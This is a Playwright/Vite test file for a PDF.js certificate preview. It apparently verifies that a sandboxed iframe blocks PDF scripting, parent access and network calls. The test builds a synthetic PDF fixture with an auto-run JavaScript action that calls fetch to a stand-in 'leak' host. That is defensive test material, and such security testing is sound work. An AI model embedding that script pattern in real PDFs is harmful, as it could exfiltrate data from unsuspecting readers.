import test from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { createServer } from 'vite';
import { chromium } from '@playwright/test';

const webRoot = fileURLToPath(new URL('..', import.meta.url));

function buildSyntheticPdfBytes() {
  const stream1 = 'BT /F1 12 Tf 20 150 Td (Synthetic certificate) Tj ET';
  const stream2 = 'BT /F1 12 Tf 20 150 Td (Second page) Tj ET';
  const objects = [
    '1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (globalThis.PDF_SCRIPT_EXECUTED = true; fetch("https://example.test/leak");) >> >>\nendobj\n',
    '2 0 obj\n<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 >>\nendobj\n',
    '3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Resources << /Font << /F1 5 0 R >> >> /Contents 6 0 R >>\nendobj\n',
    '4 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Resources << /Font << /F1 5 0 R >> >> /Contents 7 0 R >>\nendobj\n',
    '5 0 obj\n<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>\nendobj\n',
    `6 0 obj\n<< /Length ${Buffer.byteLength(stream1, 'latin1')} >>\nstream\n${stream1}\nendstream\nendobj\n`,
    `7 0 obj\n<< /Length ${Buffer.byteLength(stream2, 'latin1')} >>\nstream\n${stream2}\nendstream\nendobj\n`,
  ];
  let body = '%PDF-1.4\n';
  const offsets = [0];
  for (const obj of objects) {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += obj;
  }
  const xrefStart = Buffer.byteLength(body, 'latin1');
  let xref = `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (let i = 1; i < offsets.length; i += 1) {
    xref += `${String(offsets[i]).padStart(10, '0')} 00000 n \n`;
  }
  const trailer = `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xrefStart}\n%%EOF\n`;
  return new Uint8Array(Buffer.from(body + xref + trailer, 'latin1'));
}

async function createSamplePdfBytes() {
  try {
    const { PDFDocument } = createRequire(new URL('../../api/package.json', import.meta.url))('pdf-lib');
    const pdf = await PDFDocument.create();
    pdf.addPage([200, 200]).drawText('Synthetic certificate');
    pdf.addPage([200, 200]).drawText('Second page');
    pdf.addJavaScript('blocked', 'globalThis.PDF_SCRIPT_EXECUTED = true; fetch("https://example.test/leak");');
    return await pdf.save();
  } catch {
    return buildSyntheticPdfBytes();
  }
}

test('PDF.js renders one page on demand in an opaque, network-blocked sandbox without PDF scripting', { timeout: 120000 }, async () => {
  const bytes = await createSamplePdfBytes();
  const server = await createServer({ root: webRoot, server: { host: '127.0.0.1', port: 0, hmr: false }, appType: 'spa' });
  await server.listen();
  let browser;
  try {
    browser = await chromium.launch({ headless: true });
    const page = await browser.newPage();
    const errors = [];
    const diagnostics = [];
    page.on('pageerror', error => errors.push(error.message));
    const consoleError = message => {
      if (message.type() === 'error' && diagnostics.length < 10) diagnostics.push(message.text().slice(0, 500));
    };
    page.on('console', consoleError);
    const base = `http://127.0.0.1:${server.httpServer.address().port}`;
    await page.route(base + '/', route => route.fulfill({ contentType: 'text/html', body: '<!doctype html><html><body><div id="test-root"></div></body></html>' }));
    await page.goto(base);
    await page.evaluate(async () => {
      await import('/@react-refresh').then(m => { m.injectIntoGlobalHook(window); window.$RefreshReg$ = () => {}; window.$RefreshSig$ = () => type => type; window.__vite_plugin_react_preamble_installed__ = true; });
      await import('/tests/credential-preview-harness.jsx');
    });
    await page.evaluate(data => window.showCredentialPreview(data), Array.from(bytes));
    const frame = page.frameLocator('iframe');
    await frame.getByText('Trang 1 / 2', { exact: true }).waitFor({ timeout: 30000 }).catch(error => {
      throw new Error(`${error.message}; browser errors=${JSON.stringify(errors)}; diagnostics=${JSON.stringify(diagnostics)}`);
    });
    page.off('console', consoleError);
    assert.equal(await page.locator('iframe').getAttribute('sandbox'), 'allow-scripts');
    assert.equal(await frame.locator('canvas').count(), 1);
    const sandbox = page.frames().find(item => item.url() === 'about:srcdoc');
    const security = await sandbox.evaluate(async () => {
      let parentBlocked = false;
      let networkBlocked = false;
      try { void parent.document.body; } catch { parentBlocked = true; }
      try { await fetch('https://example.test/leak'); } catch { networkBlocked = true; }
      return {
        origin: self.origin,
        parentBlocked,
        networkBlocked,
        scriptExecuted: globalThis.PDF_SCRIPT_EXECUTED === true,
        area: document.getElementById('page').width * document.getElementById('page').height,
        annotations: document.querySelectorAll('a,input,form,object,embed').length,
      };
    });
    assert.deepEqual({ ...security, area: 0 }, { origin: 'null', parentBlocked: true, networkBlocked: true, scriptExecuted: false, area: 0, annotations: 0 });
    assert.ok(security.area > 0 && security.area <= 4_000_000);
    await frame.getByRole('button', { name: 'Trang sau' }).click();
    await frame.getByText('Trang 2 / 2', { exact: true }).waitFor();
    await page.getByRole('button', { name: 'Đóng', exact: true }).click();
    assert.equal(await page.locator('iframe').count(), 0);
    assert.deepEqual(errors, []);
  } finally {
    if (browser) await browser.close();
    await server.close();
  }
});
